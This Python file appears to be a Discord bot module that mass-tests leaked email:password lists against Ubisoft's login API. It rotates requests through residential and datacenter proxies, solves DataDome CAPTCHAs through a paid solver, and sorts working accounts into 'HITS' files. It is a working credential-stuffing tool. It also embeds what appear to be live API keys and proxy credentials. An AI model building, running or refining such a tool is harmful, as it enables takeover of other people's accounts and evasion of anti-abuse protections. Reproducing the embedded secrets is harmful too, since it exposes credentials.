"""
checker_cog.py — Discord /check and /debugcheck commands
DataDome solved via CapSolver automatically per request.
"""

import asyncio
import base64
import io
import random
import time
from collections import defaultdict

import aiohttp
import discord
from discord import app_commands
from discord.ext import commands

import utils

UBI_APP_ID        = "1068ef52-dfd2-4e62-8ac9-37a47e6c0b78"
UBI_ORIGIN_APP_ID = "412802ed-8163-4642-a931-8299f209fecb"
UBI_SESSION_ID    = "c436e7c9-8cda-4716-abbf-91f013716fb6"
UBI_SESSIONS      = "https://public-ubiservices.ubi.com/v3/profiles/sessions"
UA                = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1"
CAPSOLVER_KEY     = "CAP-4594202E842868C60292B156F021A9DBC42D0EA8EF5D0EBEE976ABF19DAAC7E2"

MAX_COMBOS_PER_CHECK = 10_000
DEFAULT_THREADS      = 100  # lower while using capsolver to save credits

_RAW_PROXIES = [
    # iProyal residential
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-6XfQDXHm_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-C5Sulmk1_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-Uj4u9J50_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-67wtZQuF_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-7jhgpWOR_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-Q6TLjFKu_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-T7pzfC4N_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-eVR0cyo1_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-zSBxWyNp_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-KcyoSiDg_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-Ab8LWgT3_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-EWS6UkGj_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-6DmRaRJk_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-MhxJK9un_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-G40UlrqC_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-QVHllwno_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-XtinQRic_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-05Pw9Xoo_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-Z5ryytyU_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-shbDxPmO_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-xDNaiLwr_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-vgNc7Adi_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-9pnYWhX0_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-OqKMMzMh_lifetime-30m",
    "geo.iproyal.com:11205:frMh5PhW17JjkLUp:nEmTZMdjuUnQfrPC_country-de_city-drengenburg_session-H6qn0FYj_lifetime-30m",
    # New datacenter proxies
    "45.38.107.97:6014:nkqzjcbl:qxlj1mwjf8m2",
    "64.137.96.74:6641:nkqzjcbl:qxlj1mwjf8m2",
    "198.23.243.226:6361:nkqzjcbl:qxlj1mwjf8m2",
    "38.154.185.97:6370:nkqzjcbl:qxlj1mwjf8m2",
    "191.96.254.138:6185:nkqzjcbl:qxlj1mwjf8m2",
    "198.46.161.42:5092:nkqzjcbl:qxlj1mwjf8m2",
    "64.137.10.153:5803:nkqzjcbl:qxlj1mwjf8m2",
    "104.164.49.38:7693:nkqzjcbl:qxlj1mwjf8m2",
    "23.26.71.145:5628:nkqzjcbl:qxlj1mwjf8m2",
    "104.239.107.47:5699:nkqzjcbl:qxlj1mwjf8m2",
]

PROXIES = []
for _p in _RAW_PROXIES:
    _parts = _p.split(":")
    if len(_parts) == 4:
        _h, _port, _u, _pw = _parts
        PROXIES.append(f"http://{_u}:{_pw}@{_h}:{_port}")

def _rproxy() -> str:
    return random.choice(PROXIES)

def _rproxy_bare(proxy_url: str) -> str:
    """Return host:port:user:pass format for CapSolver."""
    # http://user:pass@host:port -> user:pass@host:port
    p = proxy_url.replace("http://", "")
    # user:pass@host:port -> host:port:user:pass
    if "@" in p:
        userpass, hostport = p.split("@", 1)
        return f"{hostport}:{userpass}"
    return p

def _headers(auth: str, dd_cookie: str = "") -> dict:
    h = {
        "Content-Type"              : "application/json",
        "Ubi-AppId"                 : UBI_APP_ID,
        "Ubi-Origin-AppId"          : UBI_ORIGIN_APP_ID,
        "Ubi-SessionId"             : UBI_SESSION_ID,
        "Authorization"             : auth,
        "User-Agent"                : UA,
        "Ubi-RequestedPlatformType" : "uplay",
        "Accept"                    : "application/json",
        "Origin"                    : "https://connect.ubisoft.com",
        "Sec-Fetch-Site"            : "cross-site",
        "Sec-Fetch-Mode"            : "cors",
    }
    if dd_cookie:
        h["Cookie"] = f"datadome={dd_cookie}"
    return h


# ── CapSolver DataDome ────────────────────────────────────────────────────────

async def _solve_datadome(session: aiohttp.ClientSession, proxy_url: str, captcha_url: str = "") -> str | None:
    """Solve DataDome CAPTCHA via CapSolver. Returns datadome cookie value or None."""
    task_payload = {
        "clientKey": CAPSOLVER_KEY,
        "task": {
            "type"       : "DatadomeSliderTask",
            "websiteURL" : "https://public-ubiservices.ubi.com/v3/profiles/sessions",
            "captchaUrl" : captcha_url or "https://geo.captcha-delivery.com/captcha/",
            "proxy"      : _rproxy_bare(proxy_url),
            "userAgent"  : UA,
        }
    }
    try:
        async with session.post(
            "https://api.capsolver.com/createTask",
            json=task_payload,
            ssl=False,
            timeout=aiohttp.ClientTimeout(total=15),
        ) as r:
            data = await r.json(content_type=None)
    except Exception:
        return None

    task_id = data.get("taskId")
    if not task_id:
        return None

    # Poll for result
    for _ in range(24):  # max ~72 seconds
        await asyncio.sleep(3)
        try:
            async with session.post(
                "https://api.capsolver.com/getTaskResult",
                json={"clientKey": CAPSOLVER_KEY, "taskId": task_id},
                ssl=False,
                timeout=aiohttp.ClientTimeout(total=10),
            ) as r:
                result = await r.json(content_type=None)
        except Exception:
            continue

        status = result.get("status")
        if status == "ready":
            cookie = result.get("solution", {}).get("cookie", "")
            # cookie may come as "datadome=VALUE" or just "VALUE"
            if cookie.startswith("datadome="):
                cookie = cookie.split("=", 1)[1]
            return cookie if cookie else None
        if status == "failed":
            return None

    return None


# ── Single account check ──────────────────────────────────────────────────────

async def _check_one(session: aiohttp.ClientSession, email: str, password: str) -> tuple:
    token = base64.b64encode(f"{email}:{password}".encode()).decode()
    proxy = _rproxy()

    # First attempt — no cookie
    try:
        async with session.post(
            UBI_SESSIONS,
            headers=_headers(f"Basic {token}"),
            json={},
            ssl=False,
            proxy=proxy,
            timeout=aiohttp.ClientTimeout(total=20),
        ) as r:
            status = r.status
            try:
                data = await r.json(content_type=None)
            except Exception:
                data = {}
    except asyncio.TimeoutError:
        return "INACCESSIBLE", f"{email}:{password}"
    except Exception as e:
        return "ERRORS", f"{email}:{password} | {str(e)[:60]}"

    # DataDome CAPTCHA triggered — solve it and retry
    captcha_url = data.get("url", "")
    if status == 403 and "captcha-delivery.com" in captcha_url:
        dd_cookie = await _solve_datadome(session, proxy, captcha_url)
        if not dd_cookie:
            return "INACCESSIBLE", f"{email}:{password} | captcha_unsolved"

        # Retry with solved cookie
        try:
            async with session.post(
                UBI_SESSIONS,
                headers=_headers(f"Basic {token}", dd_cookie),
                json={},
                ssl=False,
                proxy=proxy,
                timeout=aiohttp.ClientTimeout(total=20),
            ) as r:
                status = r.status
                try:
                    data = await r.json(content_type=None)
                except Exception:
                    data = {}
        except Exception as e:
            return "ERRORS", f"{email}:{password} | {str(e)[:60]}"

    # Categorise
    twofa  = data.get("twoFactorAuthenticationTicket")
    ticket = data.get("ticket")
    pid    = data.get("profileId") or data.get("userId")
    msg    = data.get("message", "").lower()
    code   = data.get("errorCode", 0)

    if ticket:
        return "VALID_NFA", f"{email}:{password} | UID:{pid}"
    if twofa:
        return "VALID_2FA", f"{email}:{password}"
    if status == 401:
        if "banned" in msg or code in (2008, 2009):
            return "BANNED", f"{email}:{password}"
        return "INVALID", f"{email}:{password}"
    if status == 403:
        if "banned" in msg:
            return "BANNED", f"{email}:{password}"
        return "INACCESSIBLE", f"{email}:{password}"
    if status == 429:
        return "INACCESSIBLE", f"{email}:{password}"
    return "INACCESSIBLE", f"{email}:{password}"


async def run_check(combos: list, threads: int = DEFAULT_THREADS) -> dict:
    results   = defaultdict(list)
    semaphore = asyncio.Semaphore(threads)
    lock      = asyncio.Lock()
    connector = aiohttp.TCPConnector(limit=threads + 50, ssl=False)

    async def bounded(session, email, password):
        async with semaphore:
            cat, line = await _check_one(session, email, password)
            async with lock:
                results[cat].append(line)

    async with aiohttp.ClientSession(connector=connector) as session:
        await asyncio.gather(*[bounded(session, e, p) for e, p in combos])

    return dict(results)


class Checker(commands.Cog):
    def __init__(self, bot):
        self.bot     = bot
        self.running = {}

    @app_commands.command(name="debugcheck", description="[Owner] Test one account and show raw Ubisoft response.")
    @app_commands.describe(combo="email:password to test")
    async def debugcheck(self, interaction: discord.Interaction, combo: str):
        if not await utils.owner_only(interaction):
            return
        await interaction.response.defer(ephemeral=True)

        if ":" not in combo:
            return await interaction.followup.send("❌ Format: `email:password`", ephemeral=True)

        email, password = combo.split(":", 1)
        token = base64.b64encode(f"{email}:{password}".encode()).decode()
        proxy = _rproxy()

        try:
            async with aiohttp.ClientSession() as session:
                # First attempt
                async with session.post(
                    UBI_SESSIONS,
                    headers=_headers(f"Basic {token}"),
                    json={},
                    ssl=False,
                    proxy=proxy,
                    timeout=aiohttp.ClientTimeout(total=20),
                ) as r:
                    status = r.status
                    body   = await r.text()

                data = {}
                try:
                    import json
                    data = json.loads(body)
                except Exception:
                    pass

                # If DataDome CAPTCHA
                captcha_url = data.get("url", "")
                if status == 403 and "captcha-delivery.com" in captcha_url:
                    await interaction.followup.send(
                        f"⏳ DataDome CAPTCHA detected. Solving via CapSolver...",
                        ephemeral=True)

                    dd_cookie = await _solve_datadome(session, proxy, captcha_url)
                    if dd_cookie:
                        async with session.post(
                            UBI_SESSIONS,
                            headers=_headers(f"Basic {token}", dd_cookie),
                            json={},
                            ssl=False,
                            proxy=proxy,
                            timeout=aiohttp.ClientTimeout(total=20),
                        ) as r2:
                            status = r2.status
                            body   = await r2.text()
                        await interaction.followup.send(
                            f"**HTTP {status}** (after CAPTCHA solve)\n```json\n{body[:1800]}\n```",
                            ephemeral=True)
                    else:
                        await interaction.followup.send(
                            "❌ CapSolver failed to solve CAPTCHA. Check your balance at capsolver.com",
                            ephemeral=True)
                else:
                    await interaction.followup.send(
                        f"**HTTP {status}** (proxy: `{proxy.split('@')[-1]}`)\n```json\n{body[:1800]}\n```",
                        ephemeral=True)

        except Exception as e:
            await interaction.followup.send(f"❌ Exception: `{e}`", ephemeral=True)

    @app_commands.command(name="check", description="Bulk check Ubisoft accounts from a .txt file.")
    @app_commands.describe(
        file="Upload a .txt file with email:pass combos",
        threads="Concurrent threads (default 100, max 500)"
    )
    async def check(self, interaction: discord.Interaction,
                    file: discord.Attachment,
                    threads: int = DEFAULT_THREADS):
        if not await utils.owner_only(interaction):
            return

        if interaction.user.id in self.running:
            return await interaction.response.send_message("❌ Already running a check.", ephemeral=True)

        if not file.filename.endswith(".txt"):
            return await interaction.response.send_message("❌ Please upload a .txt file.", ephemeral=True)

        threads = max(1, min(threads, 500))
        await interaction.response.defer(ephemeral=True)

        try:
            raw  = await file.read()
            text = raw.decode("utf-8", errors="ignore")
        except Exception as e:
            return await interaction.followup.send(f"❌ Could not read file: `{e}`", ephemeral=True)

        combos = []
        for line in text.splitlines():
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            parts = line.split(":", 1)
            if len(parts) == 2:
                combos.append((parts[0].strip(), parts[1].strip()))

        if not combos:
            return await interaction.followup.send("❌ No valid combos found.", ephemeral=True)

        if len(combos) > MAX_COMBOS_PER_CHECK:
            return await interaction.followup.send(
                f"❌ Max {MAX_COMBOS_PER_CHECK:,} combos per check. File has {len(combos):,}.",
                ephemeral=True)

        self.running[interaction.user.id] = True

        progress_msg = await interaction.followup.send(
            embed=discord.Embed(
                title="🔄 Checking...",
                description=(
                    f"**{len(combos):,}** combos · **{threads}** threads\n"
                    f"**{len(PROXIES)}** residential proxies · CapSolver active\n"
                    "Please wait..."
                ),
                color=0x5865F2),
            ephemeral=True, wait=True)

        start = time.time()
        try:
            results = await run_check(combos, threads)
        except Exception as e:
            self.running.pop(interaction.user.id, None)
            return await progress_msg.edit(
                embed=discord.Embed(title="❌ Check failed", description=f"`{e}`", color=0xFF0000))

        self.running.pop(interaction.user.id, None)
        elapsed = int(time.time() - start)
        m, s    = divmod(elapsed, 60)
        total   = len(combos)

        nfa     = len(results.get("VALID_NFA", []))
        twofa   = len(results.get("VALID_2FA", []))
        invalid = len(results.get("INVALID", []))
        banned  = len(results.get("BANNED", []))
        inac    = len(results.get("INACCESSIBLE", []))
        errors  = len(results.get("ERRORS", []))

        embed = discord.Embed(title="✅ Check Complete", color=0x57F287 if nfa > 0 else 0x5865F2)
        embed.add_field(name="📊 Total",        value=f"`{total:,}`",                        inline=True)
        embed.add_field(name="⏱ Time",          value=f"`{m}m {s}s`",                        inline=True)
        embed.add_field(name="⚡ CPM",           value=f"`{int(total/max(elapsed,1)*60):,}`", inline=True)
        embed.add_field(name="✅ Valid NFA",     value=f"`{nfa:,}`",                          inline=True)
        embed.add_field(name="🔐 Valid 2FA",     value=f"`{twofa:,}`",                        inline=True)
        embed.add_field(name="❌ Invalid",       value=f"`{invalid:,}`",                      inline=True)
        embed.add_field(name="🚫 Banned",        value=f"`{banned:,}`",                       inline=True)
        embed.add_field(name="⚠️ Inaccessible", value=f"`{inac:,}`",                         inline=True)
        embed.add_field(name="💥 Errors",        value=f"`{errors:,}`",                       inline=True)

        files = []
        for cat, fname in [
            ("VALID_NFA",    "HITS_NFA.txt"),
            ("VALID_2FA",    "VALID_2FA.txt"),
            ("BANNED",       "BANNED.txt"),
            ("INVALID",      "INVALID.txt"),
            ("INACCESSIBLE", "INACCESSIBLE.txt"),
            ("ERRORS",       "ERRORS.txt"),
        ]:
            lines = results.get(cat, [])
            if lines:
                content = "\n".join(lines).encode("utf-8")
                files.append(discord.File(io.BytesIO(content), filename=fname))

        await progress_msg.edit(embed=embed)

        if files:
            await interaction.followup.send(
                content=f"📁 **Results** — {len(files)} file(s):",
                files=files,
                ephemeral=True)


async def setup(bot):
    await bot.add_cog(Checker(bot))
